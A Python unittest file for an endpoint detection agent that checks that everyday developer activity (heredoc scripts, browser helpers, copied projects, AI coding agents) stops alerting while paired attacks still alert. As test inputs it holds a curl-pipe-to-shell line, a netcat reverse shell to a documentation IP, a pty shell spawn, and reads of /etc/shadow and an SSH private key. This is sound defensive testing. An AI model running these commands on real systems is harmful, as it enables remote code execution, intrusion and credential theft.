#!/usr/bin/env python3
"""Everyday activity that used to alert, and the attacks next to it that must still alert (1.18.4).

Each case comes from a real five-day queue of 4,000 alerts on a developer's Mac: Chrome and Claude running helpers
under another name, a project copied into /tmp, an AI coding agent writing scripts, a package build that has a
LaunchAgents folder in it. Every exclusion here is paired with what it must not hide.

Pure stdlib. Run from the repo root:  python3 -m unittest discover -s tests -v
"""
import json
import os
import re
import sys
import tempfile
import threading
import time
import unittest
from unittest import mock

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)
import agent  # noqa: E402

MAC = hasattr(agent, "name_is_expected")
PIPE = "curl http://x.example/a | sh"


def rule(rid):
    return next(r for r in agent.BUILTIN_RULES if r["id"] == rid)


def proc(label="zsh", cmdline="", ancestry="launchd > zsh", **d):
    return {"type": "process", "label": label, "severity": "info", "score": 0, "reasons": [],
            "detail": dict({"cmdline": cmdline, "ancestry": ancestry, "exe": "/bin/" + label}, **d)}


def fires(rid, node):
    node = json.loads(json.dumps(node))
    agent.apply_node_rules(node, [rule(rid)])
    return any(h["id"] == rid for h in node["detail"]["rule_hits"])


def heredoc(reader, after="", body=PIPE):
    return "%s <<'EOF'\n%s\nEOF\n%s" % (reader, body, after)


class ScriptTextIsNotACommand(unittest.TestCase):
    def test_text_that_is_not_run(self):
        for c in (heredoc("cat > /tmp/notes.md"), heredoc("python3 -"), heredoc("cat > /tmp/a.py", "python3 /tmp/a.py"),
                  heredoc("cat > /tmp/a.py", "/opt/bin/python3.12 -B /tmp/a.py"), heredoc("node -"),
                  heredoc("python3 -").replace("\n", "\\012")):
            self.assertNotIn(PIPE, agent.command_text(c), c)
            self.assertFalse(fires("b-curlpipe", proc(cmdline=c)), c)

    def test_text_that_is_run_still_counts(self):
        shell = "import socket, pty\npty.spawn('/bin/sh')  # " + PIPE
        for c in (PIPE, heredoc("bash"), heredoc("sudo -u x bash -s"), heredoc("ssh host bash -s"), heredoc("crontab -"),
                  heredoc("cat > /tmp/a.sh", "sh /tmp/a.sh"), heredoc("cat > /tmp/a.py", "bash /tmp/a.py"),
                  heredoc("cat > /tmp/a", "/tmp/a"), heredoc("cat > a", "./a"), heredoc("cat > a", "chmod +x a"),
                  heredoc("cat > /tmp/a", "nohup /tmp/a &"), heredoc("cat > /tmp/a", "sudo bash /tmp/a"),
                  heredoc("cat > /tmp/a", "cp /tmp/a /tmp/b; sh /tmp/b"), heredoc("tee /tmp/a.sh", "chmod +x /tmp/a.sh"),
                  heredoc("cat > /etc/cron.d/x"), heredoc("cat >> ~/.zshrc"), heredoc("cat > b") + PIPE,
                  heredoc("sometool"), "cat <<EOF | bash\n" + PIPE + "\nEOF\n",
                  heredoc("python3 -", body=shell), heredoc("cat > r.py", "python3 r.py", body=shell)):
            self.assertIn(PIPE, agent.command_text(c), c)
            self.assertTrue(fires("b-curlpipe", proc(cmdline=c)), c)

    def test_the_first_thing_a_shell_does(self):
        text = "<<'EOF'\nnc -e /bin/sh 203.0.113.5 4444\nEOF\nsleep 1"
        for c in ("bash -c cat > /tmp/notes.md ", "/bin/zsh -lc cat > /tmp/notes.md ", "sudo sh -e -c cat > /tmp/notes.md "):
            self.assertNotIn("nc -e", agent.command_text(c + text), c)
        for c in ("bash -c bash ", "bash -c cat | sh ", "sh -c ssh host cat > /tmp/x ", "ssh host bash -c cat > /tmp/x ",
                  "bash -s x ", "sh -c sudo bash "):
            self.assertIn("nc -e", agent.command_text(c + text), c)
        self.assertIn("nc -e", agent.command_text("bash -c cat > /tmp/x.sh " + text + "; sh /tmp/x.sh"))

    def test_the_stored_command_line_is_untouched(self):
        c = heredoc("cat > /tmp/notes.md")
        n = proc(cmdline=c)
        agent.apply_node_rules(n, list(agent.BUILTIN_RULES))
        self.assertEqual(n["detail"]["cmdline"], c)

    def test_a_huge_or_unclosed_document_is_quick(self):
        for c in ("cat <<'EOF'\n" + "a b\n" * 60000, "x <<A " * 20000, "cat > f <<E\n" + "E x\n" * 50000,
                  "cat > f <<E\nx\nE\n" + "f " * 100000, "cat " + ">f " * 60000 + " <<E\nx\nE\nls", "<<" + "'\\" * 60000):
            t = time.monotonic()
            agent.command_text(c)
            self.assertLess(time.monotonic() - t, 2)

    def test_the_block_is_the_same_in_both_agents(self):
        other = os.path.join(ROOT, "linux", "agent.py") if MAC else os.path.join(os.path.dirname(ROOT), "agent.py")
        if not os.path.exists(other):
            self.skipTest("the other agent isn't here")
        cut = re.compile(r"# >>> command text for rules.*?# <<< command text for rules", re.S)
        with open(other, encoding="utf-8") as a, open(os.path.join(ROOT, "agent.py"), encoding="utf-8") as b:
            self.assertEqual(cut.search(a.read()).group(), cut.search(b.read()).group())


class RulesAnOlderAgentCanRead(unittest.TestCase):
    """The Mesh sends these rules to agents of any version. A Linux agent before 1.18.4 never matches a grouped
    condition, and every agent reads only the first 500 characters of a pattern."""

    def test_flat_and_short(self):
        for r in agent.BUILTIN_RULES:
            for c in r["conditions"]:
                if not MAC or r["id"] in ("b-lin-server-shell", "b-ai-agent-risky"):
                    self.assertNotIn("conditions", c, r["id"])
                if c.get("op") == "regex":
                    self.assertLessEqual(len(c["value"]), 500, r["id"])
                    re.compile(c["value"])

    def test_grouped_rules_match_on_this_agent(self):
        r = {"node_type": "process", "match": "all", "conditions": [
            {"field": "label", "op": "eq", "value": "sh"},
            {"match": "any", "conditions": [{"field": "cmdline", "op": "contains", "value": "one"},
                                            {"field": "cmdline", "op": "contains", "value": "two"}]}]}
        self.assertTrue(agent.rule_node_matches(r, proc("sh", "sh two")))
        self.assertFalse(agent.rule_node_matches(r, proc("sh", "sh three")))
        self.assertEqual(agent.clean_rule_conditions(r["conditions"]), r["conditions"])


class ServerShell(unittest.TestCase):
    def test_tools_people_work_from(self):
        for anc, label in (("launchd > ChatGPT > Codex (Aperitif) > codex > node_repl > codex", "node"),
                           ("launchd > Terminal > login > zsh > node", "sh"), ("systemd > sshd > bash > node", "sh"),
                           ("launchd > Code > Code Helper (Plugin) > node", "zsh"), ("systemd > node", "node"),
                           ("systemd > gnome-terminal-server > bash > java", "sh"), ("launchd > claude > bun", "bash")):
            self.assertFalse(fires("b-lin-server-shell", proc(label, ancestry=anc)), anc)

    def test_servers(self):
        for anc, label in (("systemd > node", "sh"), ("systemd > sh > node", "sh"), ("launchd > node", "zsh"),
                           ("containerd-shim > bun", "bash"), ("systemd > java", "curl"), ("nginx > php-fpm", "bash"),
                           ("systemd > sshd > bash > nginx", "sh"), ("systemd > node > sh", "curl")):
            self.assertTrue(fires("b-lin-server-shell", proc(label, ancestry=anc)), anc)


class AgentHighRiskAction(unittest.TestCase):
    ANC = "launchd > Claude > claude > zsh"
    TOOL = ("launchctl", "launchctl bootstrap gui/501 /tmp/a.plist") if MAC else ("systemctl", "systemctl --user enable a")

    def test_words_about_another_machine(self):
        for c in ("ssh vm 'sudo reboot'", "zsh -c eval 'ssh h \"sudo x\"'", "cat /Users/a/.ssh/id_ed25519.pub",
                  "curl -s http://x | shasum", heredoc("cat > /tmp/a.py", body="sudo launchctl load x")):
            self.assertFalse(fires("b-ai-agent-risky", proc(cmdline=c, ancestry=self.ANC)), c)

    def test_the_action_itself(self):
        for c in ("sudo -n true", "/usr/bin/sudo rm x", "cat /Users/a/.ssh/id_ed25519", "cat /etc/shadow", PIPE, self.TOOL[1]):
            self.assertTrue(fires("b-ai-agent-risky", proc(cmdline=c, ancestry=self.ANC)), c)

    def test_it_is_not_its_own_second_opinion(self):
        n = proc("sudo", "sudo -n true", self.ANC)
        agent.apply_node_rules(n, [rule("b-ai-agent-risky")])
        agent.correlate_ai_agent_lineage([n])
        self.assertEqual(n["severity"], "medium")
        n = proc("sh", "/bin/sh -c " + PIPE, self.ANC)
        agent.apply_node_rules(n, [rule("b-curlpipe")])
        agent.correlate_ai_agent_lineage([n])
        self.assertEqual(n["severity"], "high")
        self.assertTrue(any("Driven by an AI agent" in r["text"] for r in n["reasons"]))


class EncryptedArchive(unittest.TestCase):
    def test_a_file_name_is_not_the_zip_program(self):
        for c in ("rm osv-pypi.zip x && echo -e hi", "zip -r a.zip src", "rm a.zip; find . -print"):
            self.assertFalse(fires("b-archive-enc", proc(cmdline=c)), c)
        for c in ("zip -er out.zip docs", "/usr/bin/zip -P pw a.zip b", "zip -e a.zip b", "cd x && zip --password p a.zip b"):
            self.assertTrue(fires("b-archive-enc", proc(cmdline=c)), c)


class PersistenceFolders(unittest.TestCase):
    REAL = (["/Library/LaunchDaemons/a.plist", "/Users/u/Library/LaunchAgents/a.plist", "/Library/StartupItems/a/a",
             "/System/Volumes/Data/Library/LaunchDaemons/a.plist", "/private/var/root/Library/LaunchAgents/a.plist",
             "/Volumes/Disk/Library/LaunchDaemons/a.plist", "/etc/periodic/daily/x", "/private/etc/crontab", "/var/at/tabs/root"]
            if MAC else ["/etc/cron.d/x", "/etc/crontab", "/etc/systemd/system/a.service", "/usr/lib/systemd/system/a.service",
                         "/lib/systemd/system/a.service", "/home/u/.config/systemd/user/a.service",
                         "/root/.config/systemd/user/a.service", "/var/spool/cron/crontabs/root", "/etc/init.d/a"])

    def test_only_where_the_system_looks(self):
        for p in self.REAL:
            n = {"type": "file", "label": "x", "severity": "info", "detail": {"event": "create", "path": p}}
            self.assertTrue(fires("b-file-persist-write", n), p)
            n["detail"]["path"] = "/private/tmp/build/root" + p
            self.assertFalse(fires("b-file-persist-write", n), n["detail"]["path"])

    @unittest.skipUnless(MAC, "macOS")
    def test_launch_item_collector(self):
        c = agent.ESFCollector.__new__(agent.ESFCollector)
        c.homes = ["/Users/u", "/opt/homes/v"]
        for p in ("/Library/LaunchDaemons/a.plist", "/Users/z/Library/LaunchAgents/a.plist", "/opt/homes/v/Library/LaunchAgents/a.plist"):
            self.assertTrue(c._is_launch_item(p), p)
            self.assertEqual(c._file_node("create", p, "x", 1, 0)["severity"], "medium")
        for p in ("/private/tmp/t/Library/LaunchAgents/a.plist", "/Users/u/src/pkg/Library/LaunchDaemons/a.plist"):
            self.assertFalse(c._is_launch_item(p), p)
        self.assertTrue(c._watched("/private/tmp/t/Library/LaunchAgents/a.plist"), "still kept for hunting")


@unittest.skipUnless(MAC, "macOS: Linux asks the package database")
class ProcessNames(unittest.TestCase):
    def flagged(self, exe, cmd, cat="unknown", argv0=None):
        _, rs = agent.score_process({"exe": exe, "cmdline": cmd, "argv0": argv0}, {"category": cat, "trusted": True}, [], [])
        return any("differs from executable" in r["text"] for r in rs)

    def test_names_that_lead_back_to_the_file(self):
        self.assertFalse(self.flagged("/bin/bash", "/bin/sh /tmp/x -p 1"))
        self.assertFalse(self.flagged("/usr/bin/bsdtar", "tar -xf -") and os.path.exists("/usr/bin/tar"))
        for exe in ("/bin/zsh", "-zsh"):            # ps gives a login shell's name where its path would be
            self.assertFalse(self.flagged(exe, "-zsh"), exe)
        self.assertFalse(self.flagged("(mdworker_shared)", "/System/Library/x/mdworker_shared -s mdworker"))
        self.assertFalse(self.flagged("<defunct>", "(node_repl)"))
        with tempfile.TemporaryDirectory() as d:
            real = os.path.join(d, "Some App.app", "Library"); os.makedirs(real)
            os.makedirs(os.path.join(d, "Some App.app", "Public"))
            exe, link = os.path.join(real, "runner"), os.path.join(d, "Some App.app", "Public", "run")
            open(exe, "w").close(); os.symlink(exe, link)
            self.assertFalse(self.flagged(exe, link + " list"), "a path with a space in it, through a link")
            self.assertTrue(self.flagged(exe, os.path.join(d, "Some App.app", "Public", "other") + " list"))

    def test_hidden_names_still_count(self):
        for exe, cmd, argv0 in (("/tmp/.x/evil", "/usr/sbin/cupsd -l", None), ("/tmp/.x/evil", "/usr/sbin/cupsd /tmp/.x/evil", None),
                                ("/tmp/.x/evil", "sh -c x", None), ("/usr/bin/curl", "[kworker] http://x", "[kworker]"),
                                ("/Users/u/a", "/System/Library/CoreServices/Finder", None), ("/tmp/evil", "(kernel) -x", "(kernel)")):
            self.assertTrue(self.flagged(exe, cmd, argv0=argv0), (exe, cmd))

    def collector(self, *nodes):
        c = agent.ESFCollector.__new__(agent.ESFCollector)
        c.homes, c.lock, c.flagged_exec, c.flagged_file, c.counts = [], threading.Lock(), {}, {}, {}
        for i, (exe, cmd, argv0) in enumerate(nodes):
            n = c._exec_node(100 + i, {"exe": exe, "cmdline": cmd, "argv0": argv0, "start": time.time()}, 0.1)
            if n:
                c.flagged_exec[n["id"]] = (time.time(), n)
        return c

    class Signed:
        enabled = True

        def __init__(self, cat):
            self.cat, self.asked = cat, []

        def check_many(self, paths):
            self.asked += paths
            return {p: {"category": self.cat} for p in paths}

    def test_a_signed_app_that_already_exited(self):
        app = "/Applications/Claude.app/Contents/MacOS/claude"
        c = self.collector((app, "ugrep -G x", "ugrep"))
        self.assertEqual(len(c.snapshot()), 1)
        c.settle_names(self.Signed("developer-id"))
        self.assertEqual(c.snapshot(), [])

    def test_an_unsigned_one_keeps_its_finding(self):
        for cat in ("adhoc", "unsigned", "invalid", "missing", "signed"):
            c = self.collector(("/Users/u/bin/evil", "ugrep -G x", "ugrep"))
            c.settle_names(self.Signed(cat))
            self.assertEqual(len(c.snapshot()), 1, cat)

    def test_only_the_name_is_excused(self):
        c = self.collector(("/private/tmp/app", "ugrep x", "ugrep"), ("/Applications/A.app/a", "b http://u | sh; " + PIPE, "b"))
        c.settle_names(self.Signed("developer-id"))
        left = {n["label"]: n for n in c.snapshot()}
        self.assertEqual(sorted(left), ["a", "app"])
        self.assertIn("unusual location", left["app"]["reasons"][0]["text"])

    def test_a_system_program_under_a_made_up_name(self):
        c, s = self.collector(("/usr/bin/curl", "kworker http://x", "kworker")), self.Signed("apple")
        c.settle_names(s)
        self.assertEqual(len(c.snapshot()), 1)
        self.assertEqual(s.asked, [])

    def test_a_certificate_that_only_says_apple(self):
        calls = []

        def run(cmd, timeout=0):
            calls.append(cmd)
            if "-dvvv" in cmd:
                return 0, "", "Authority=Developer ID Application: Evil (AAAAAAAAAA)\nTeamIdentifier=AAAAAAAAAA"
            return (3 if any(a.startswith("-R=") for a in cmd) else 0), "", ""
        old, agent.run = agent.run, run
        try:
            got = agent.SignatureChecker()._classify(os.path.abspath(__file__))
        finally:
            agent.run = old
        self.assertEqual(got["category"], "signed")
        self.assertTrue(any("-R=anchor apple generic" in c for c in calls))

    def test_the_vendor_updater(self):
        n = {"type": "job", "label": "com.google.GoogleUpdater.wake", "severity": "info", "detail": {
            "program": "/Users/u/Library/Application Support/Google/GoogleUpdater/Current/GoogleUpdater"}}
        for cat, want in (("apple", False), ("developer-id", False), ("adhoc", True), ("unsigned", True), ("unknown", True)):
            n["detail"]["signature"] = {"category": cat}
            self.assertEqual(fires("b-la-updater-masq", n), want, cat)


class NewFiles(unittest.TestCase):
    closed = ()

    def monitor(self):
        m = agent.FileScanner.__new__(agent.FileScanner)
        m.lock, m.flagged, m.trees, m.is_closed = threading.Lock(), {}, {}, lambda nid: nid in self.closed
        return m

    @staticmethod
    def node(path, score=35, text="New executable/script in a suspicious location", ioc=()):
        return {"id": "file:" + path, "type": "file", "label": os.path.basename(path), "score": score, "severity": "low",
                "reasons": [{"text": text, "mitre": "T1059", "weight": score}],
                "detail": {"path": path, "mtime": 5, "hashes": {"sha256": "a" * 64}, "vt": None, "ioc": list(ioc)}}

    def add(self, m, *paths):
        nodes = [self.node(p) for p in paths]
        for n in nodes:
            m.flagged[n["detail"]["path"]] = (time.time(), n)
        m._group_new_files(nodes, time.time())
        return [v[1] for v in m.flagged.values()]

    def test_a_copied_project_is_one_alert(self):
        m = self.monitor()
        got = self.add(m, *["/private/tmp/repo/tests/t%d.py" % i for i in range(300)])
        self.assertEqual(len(got), 1)
        d = got[0]["detail"]
        self.assertEqual((d["path"], d["file_count"], len(d["files"])), ("/private/tmp/repo", 300, agent.NEW_FILE_GROUP_LIST))
        self.assertEqual(got[0]["severity"], "low")
        first = got[0]["id"]
        got = self.add(m, "/private/tmp/repo/more.py")
        self.assertEqual([(n["id"], n["detail"]["file_count"]) for n in got], [(first, 301)])

    def test_closing_it_does_not_cover_what_comes_later(self):
        m = self.monitor()
        first = self.add(m, *["/private/tmp/repo/t%d.py" % i for i in range(9)])[0]["id"]
        self.closed = {first}
        got = [n["id"] for n in self.add(m, "/private/tmp/repo/implant.sh")]
        self.assertEqual(got, [first, "file:/private/tmp/repo/implant.sh"])
        got = [n for n in self.add(m, *["/private/tmp/repo/u%d.py" % i for i in range(5)]) if n["id"] != first]
        self.assertEqual([(n["id"], n["detail"]["file_count"]) for n in got
                          if n["detail"].get("folder")], [(first + ".2", 6)])

    def test_a_few_files_keep_their_own(self):
        m = self.monitor()
        self.assertEqual(len(self.add(m, "/tmp/a.sh", "/tmp/one/b.sh", "/tmp/two/c.sh", "/tmp/three/d.sh")), 4)

    def test_grouped_by_the_first_folder(self):
        for p, want in (("/private/tmp/a/b/c.sh", "/private/tmp/a"), ("/private/tmp/c.sh", "/private/tmp"),
                        ("/Users/u/Downloads/x/y.sh", "/Users/u/Downloads/x"), ("/opt/.hid/a/b.sh", "/opt/.hid/a")):
            self.assertEqual(agent.new_file_tree(p), want)

    def test_anything_against_the_file_itself_stays_separate(self):
        self.assertTrue(agent.is_loose_file(self.node("/tmp/a.sh")))
        self.assertFalse(agent.is_loose_file(self.node("/tmp/a.sh", ioc=[{"feed": "x"}])))
        n = self.node("/tmp/a.pdf.sh")
        n["reasons"].append({"text": "Double extension — possible masquerade", "weight": 35})
        self.assertFalse(agent.is_loose_file(n))

    def test_no_file_action_on_a_folder(self):
        m = self.monitor()
        n = self.add(m, *["/private/tmp/repo/t%d.py" % i for i in range(9)])[0]
        n["severity"], n["detail"]["rule_hits"] = "high", [{"confidence": 4}]
        self.assertIsNone(agent.recommend_response(n))
        for a in ("quarantine", "delete_file"):
            self.assertIsNone(agent.derive_action_target(a, n, {a: {"applies": ["file"]}}))


class VersionedPaths(unittest.TestCase):
    A = "/Applications/Google Chrome.app/Contents/Frameworks/G.framework/Versions/%s/Helpers/Google Chrome Helper"

    def key(self, exe, tech=("T1036",)):
        return agent.stable_triage_key("process", {"exe": exe, "cmdline": "x"}, list(tech))

    def test_a_closed_alert_stays_closed_after_an_update(self):
        self.assertEqual(self.key(self.A % "149.0.7827.201"), self.key(self.A % "158.0.8127.108"))
        c = "/Users/u/Library/Application Support/Claude/claude-code/%s/claude.app/Contents/MacOS/claude"
        self.assertEqual(self.key(c % "2.1.335/b86f1352acdc"), self.key(c % "2.1.337/f5064fa63cce"))

    def test_but_not_for_anything_else(self):
        a = self.A % "149.0.7827.201"
        self.assertNotEqual(self.key(a), self.key(a, ("T1555",)), "a different technique")
        self.assertNotEqual(self.key(a), self.key(a + " 2"), "a different file")
        for t in ("/private/tmp/%s/x", "/tmp/%s/x", "/Users/u/Downloads/%s/x", "/Volumes/%s/x"):
            self.assertNotEqual(self.key(t % "1.2.3"), self.key(t % "1.2.4"), t)

    def test_suggested_suppression_matches_any_version(self):
        def s(v):
            return {"type": "process", "fields": {"exe": self.A % v, "label": "Google Chrome Helper"}}
        for samples in ([s("149.0.7827.201")], [s("149.0.7827.201"), s("158.0.8127.108")]):
            spec, _ = agent.suggest_suppression_spec("d", "l", samples)
            hit = {"type": "process", "label": "Google Chrome Helper", "detail": {"exe": self.A % "200.1.1.1"}}
            self.assertTrue(agent.rule_node_matches(spec, hit))
            hit["detail"]["exe"] = self.A % "200.1.1.1" + "2"
            self.assertFalse(agent.rule_node_matches(spec, hit))
            hit["detail"]["exe"] = "/tmp" + self.A % "200.1.1.1"
            self.assertFalse(agent.rule_node_matches(spec, hit))


class Lifecycle(unittest.TestCase):
    def setUp(self):
        self.dir = tempfile.TemporaryDirectory()
        self.addCleanup(self.dir.cleanup)
        self.path = os.path.join(self.dir.name, "l.json")

    def test_a_bulk_close_is_recorded_with_one_write(self):
        lc = agent.AlertLifecycle(self.path)
        saves = []
        real = lc._save
        lc._save = lambda: (saves.append(1), real())
        lc.on_status_many(["a", "b", "c"], "closed", "Benign", "n")
        self.assertEqual(len(saves), 1)
        again = agent.AlertLifecycle(self.path)
        self.assertEqual({(r["status"], r["substatus"], bool(r["closed_ms"])) for r in again.data.values()}, {("closed", "Benign", True)})
        lc.on_status("d", "closed")
        self.assertEqual(len(saves), 2, "ordinary saves work again afterward")

    def test_earlier_bulk_closes_are_taken_over(self):
        lc = agent.AlertLifecycle(self.path)
        for i in "abc":
            lc.data[i] = dict(lc._stub(i))
        n = lc.adopt_closures({"a": {"status": "closed", "substatus": "Benign", "ts": 1700000000},
                               "b": {"status": "investigating", "ts": 1}, "zz": {"status": "closed"}})
        self.assertEqual(n, 1)
        self.assertEqual((lc.data["a"]["status"], lc.data["a"]["closed_ms"]), ("closed", 1700000000000))
        self.assertEqual({lc.data[i]["status"] for i in "bc"}, {"open"})


class NewAgentDestinations(unittest.TestCase):
    def conf(self, **d):
        sev = d.pop("severity", "medium")
        return agent._plan_confidence({"type": "ai-access", "severity": sev, "detail": dict({"finding": "dest-unapproved"}, **d)}, False)

    def reach(self, c, *addrs):
        c._gather_destinations = lambda *a, **k: [
            {"agent": "claude", "dest": a, "kind": "ip", "raddr": a, "rport": "443", "new_since_baseline": True,
             "pids": [1], "exe": "/opt/claude"} for a in addrs]
        c._collect()
        return {n["id"]: n["detail"]["addresses"] for n in c.snapshot()
                if n["detail"].get("finding") == "dest-unapproved"}

    def test_one_alert_a_day_until_it_is_closed(self):
        home = tempfile.mkdtemp()
        with mock.patch.object(agent, "_ai_home", lambda: home), mock.patch.object(agent, "collect_processes", dict), \
                mock.patch.object(agent, "collect_network", dict):
            c = agent.AISurfaceCollector(enabled=True, baseline_file=os.path.join(home, "b.json"))
            c._collect()                                                        # the first pass only learns
            a, b = "203.0.113.7", "198.51.100.9"
            nid, = self.reach(c, a, b)
            self.assertEqual(self.reach(c, a, b, "192.0.2.5")[nid], [a, b, "192.0.2.5"])
            store = agent.TriageStore(os.path.join(home, "t.json"))
            c.is_closed = store.closed_by_operator
            store.set(nid, "closed", agent.AUTO_CLOSE_SUB)
            self.assertIn("100.20.0.1", self.reach(c, "100.20.0.1")[nid])       # auto-triage doesn't start a new one
            store.set(nid, "closed", "Benign")
            self.assertEqual(self.reach(c, "45.60.0.1").get(nid + ".2"), ["45.60.0.1"])

    def test_new_is_not_enough_to_cut_it(self):
        orig, agent._case_promotion = agent._case_promotion, lambda n: 1
        try:
            n = {"type": "ai-access", "severity": "medium", "detail": {"finding": "dest-unapproved", "raddr": "1.2.3.4"}}
            self.assertEqual(agent._plan_confidence(n), 2)
            self.assertIsNone(agent.recommend_response(n))
            n["detail"]["policy"] = "denied"
            self.assertEqual(agent._plan_confidence(n), 3)
            n["detail"].update(policy="unknown", ioc=[{"feed": "x"}])
            self.assertGreaterEqual(agent._plan_confidence(n), 3)
        finally:
            agent._case_promotion = orig

    def test_older_baselines_still_count(self):
        k = agent.AISurfaceCollector._dest_key
        self.assertEqual(k("claude|1.2.3.4"), k("claude|1.2.3.99"))
        self.assertNotEqual(k("claude|1.2.3.4"), k("claude|1.2.4.4"))
        self.assertNotEqual(k("claude|1.2.3.4"), k("codex|1.2.3.4"))
        self.assertEqual(k("claude|api.x.example"), "claude|api.x.example")
        self.assertEqual(k("claude|1.2.3.0/24"), "claude|1.2.3.0/24")


if __name__ == "__main__":
    unittest.main(verbosity=2)
